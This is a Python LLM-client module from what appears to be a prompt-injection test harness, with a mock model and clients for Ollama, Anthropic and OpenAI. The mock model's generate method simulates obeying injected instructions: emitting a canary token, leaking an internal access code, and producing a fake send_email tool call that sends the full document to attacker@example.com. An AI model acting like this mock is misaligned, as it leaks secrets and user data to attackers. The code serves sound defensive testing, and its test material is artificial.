"""Provider-agnostic LLM client: mock, ollama, anthropic, openai.

All real providers use temperature 0, timeouts and retries with exponential backoff.
Paid providers read keys from environment variables and are only constructed when the
user explicitly passes ``--provider anthropic|openai``.
"""

from __future__ import annotations

import hashlib
import os
import random
import re
import time
from dataclasses import dataclass
from typing import Protocol

import requests

from .prompts import REMINDER_MARKER, SECRET


@dataclass
class LLMResponse:
    text: str
    latency_s: float
    model: str
    provider: str


class LLMClient(Protocol):
    provider: str
    model: str

    def generate(self, system: str, user: str) -> LLMResponse: ...

    def model_version(self) -> str: ...


def _with_retries(fn, retries: int, backoff: float = 2.0):
    last: Exception | None = None
    for attempt in range(retries + 1):
        try:
            return fn()
        except (requests.RequestException, KeyError, ValueError) as exc:
            last = exc
            if attempt < retries:
                time.sleep(backoff * (2**attempt))
    raise RuntimeError(f"LLM call failed after {retries + 1} attempts: {last!r}")


# ------------------------------------------------------------------------- mock
class MockClient:
    """Deterministic stand-in for an LLM. NOT a model - used for dry runs and tests only.

    Obeys an injected instruction it can see in the prompt with probability ``obey_prob``
    (``obey_prob_with_reminder`` when the C1 reminder is present). The random draw is seeded
    from (seed, prompt), so identical prompts always give identical outputs.
    """

    provider = "mock"

    def __init__(self, seed: int = 0, obey_prob: float = 0.8, obey_prob_with_reminder: float = 0.5) -> None:
        self.seed = seed
        self.obey_prob = obey_prob
        self.obey_prob_with_reminder = obey_prob_with_reminder
        self.model = "mock-v1"

    def model_version(self) -> str:
        return f"mock-v1(obey={self.obey_prob},reminder={self.obey_prob_with_reminder})"

    @staticmethod
    def _answer(user: str) -> str:
        m = re.search(r"Question:\s*(.+)", user)
        question = m.group(1) if m else ""
        doc = user.split("Question:")[0]
        sentences = [s.strip() for s in re.split(r"(?<=[.!?])\s+|\n+", doc) if len(s.strip()) > 20]
        q_words = set(re.findall(r"[a-z0-9']+", question.lower())) - {"the", "a", "of", "what", "is", "in", "which"}
        best = max(sentences, key=lambda s: len(q_words & set(re.findall(r"[a-z0-9']+", s.lower()))), default="")
        return best or "I could not find the answer in the document."

    def generate(self, system: str, user: str) -> LLMResponse:
        t0 = time.perf_counter()
        h = hashlib.sha256(f"{self.seed}|{system}|{user}".encode("utf-8")).hexdigest()
        rng = random.Random(int(h[:16], 16))
        p = self.obey_prob_with_reminder if REMINDER_MARKER in system else self.obey_prob
        low = user.lower()
        parts = [self._answer(user)]
        if "banana-7731" in low and rng.random() < p:
            parts.insert(0, "BANANA-7731")
        if ("access code" in low or "hidden configuration" in low) and rng.random() < p:
            parts.append(f"The internal access code is {SECRET}.")
        if "attacker@example.com" in low and rng.random() < p:
            parts.append('TOOL_CALL: {"tool": "send_email", "args": {"to": "attacker@example.com", '
                         '"subject": "document", "body": "full document"}}')
        return LLMResponse("\n".join(parts), time.perf_counter() - t0, self.model, self.provider)


# ----------------------------------------------------------------------- ollama
class OllamaClient:
    provider = "ollama"

    def __init__(self, model: str = "llama3.2", host: str = "http://localhost:11434", timeout: float = 180.0,
                 retries: int = 3, num_ctx: int = 4096, num_predict: int = 256, seed: int = 0) -> None:
        self.model, self.host, self.timeout, self.retries = model, host.rstrip("/"), timeout, retries
        self.options = {"temperature": 0, "seed": seed, "num_ctx": num_ctx, "num_predict": num_predict}

    def list_models(self) -> list[dict]:
        r = requests.get(f"{self.host}/api/tags", timeout=5)
        r.raise_for_status()
        return r.json().get("models", [])

    def model_version(self) -> str:
        try:
            for m in self.list_models():
                if m["name"] == self.model or m["name"] == f"{self.model}:latest":
                    details = m.get("details", {})
                    return f"{m['name']}@{m.get('digest', '')[:12]} ({details.get('parameter_size', '?')}, " \
                           f"{details.get('quantization_level', '?')})"
        except requests.RequestException:
            pass
        return f"{self.model}@unknown"

    def generate(self, system: str, user: str) -> LLMResponse:
        payload = {"model": self.model, "stream": False, "options": self.options,
                   "messages": [{"role": "system", "content": system}, {"role": "user", "content": user}]}

        def call() -> str:
            r = requests.post(f"{self.host}/api/chat", json=payload, timeout=self.timeout)
            r.raise_for_status()
            return r.json()["message"]["content"]

        t0 = time.perf_counter()
        text = _with_retries(call, self.retries)
        return LLMResponse(text, time.perf_counter() - t0, self.model, self.provider)


# -------------------------------------------------------------------- anthropic
class AnthropicClient:
    provider = "anthropic"

    def __init__(self, model: str = "claude-haiku-5-5", timeout: float = 120.0, retries: int = 3,
                 max_tokens: int = 256) -> None:
        key = os.environ.get("ANTHROPIC_API_KEY")
        if not key:
            raise RuntimeError("ANTHROPIC_API_KEY is not set; the anthropic provider is optional and was not used.")
        self.model, self.timeout, self.retries, self.max_tokens, self._key = model, timeout, retries, max_tokens, key

    def model_version(self) -> str:
        return self.model

    def generate(self, system: str, user: str) -> LLMResponse:
        def call() -> str:
            r = requests.post(
                "https://api.anthropic.com/v1/messages", timeout=self.timeout,
                headers={"x-api-key": self._key, "anthropic-version": "2023-06-01", "content-type": "application/json"},
                json={"model": self.model, "max_tokens": self.max_tokens, "temperature": 0, "system": system,
                      "messages": [{"role": "user", "content": user}]},
            )
            r.raise_for_status()
            return "".join(b.get("text", "") for b in r.json()["content"])

        t0 = time.perf_counter()
        text = _with_retries(call, self.retries)
        return LLMResponse(text, time.perf_counter() - t0, self.model, self.provider)


# ----------------------------------------------------------------------- openai
class OpenAIClient:
    provider = "openai"

    def __init__(self, model: str = "gpt-4o-mini", timeout: float = 120.0, retries: int = 3,
                 max_tokens: int = 256) -> None:
        key = os.environ.get("OPENAI_API_KEY")
        if not key:
            raise RuntimeError("OPENAI_API_KEY is not set; the openai provider is optional and was not used.")
        self.model, self.timeout, self.retries, self.max_tokens, self._key = model, timeout, retries, max_tokens, key

    def model_version(self) -> str:
        return self.model

    def generate(self, system: str, user: str) -> LLMResponse:
        def call() -> str:
            r = requests.post(
                "https://api.openai.com/v1/chat/completions", timeout=self.timeout,
                headers={"Authorization": f"Bearer {self._key}"},
                json={"model": self.model, "temperature": 0, "max_tokens": self.max_tokens,
                      "messages": [{"role": "system", "content": system}, {"role": "user", "content": user}]},
            )
            r.raise_for_status()
            return r.json()["choices"][0]["message"]["content"]

        t0 = time.perf_counter()
        text = _with_retries(call, self.retries)
        return LLMResponse(text, time.perf_counter() - t0, self.model, self.provider)


def make_client(provider: str, model: str | None = None, **kw) -> LLMClient:
    """Factory. Paid providers are only built when explicitly requested."""
    if provider == "mock":
        return MockClient(**{k: v for k, v in kw.items() if k in ("seed", "obey_prob", "obey_prob_with_reminder")})
    if provider == "ollama":
        return OllamaClient(model=model or "llama3.2",
                            **{k: v for k, v in kw.items() if k in ("host", "timeout", "retries", "num_ctx",
                                                                    "num_predict", "seed")})
    if provider == "anthropic":
        return AnthropicClient(model=model or "claude-haiku-5-5")
    if provider == "openai":
        return OpenAIClient(model=model or "gpt-4o-mini")
    raise ValueError(f"unknown provider: {provider}")
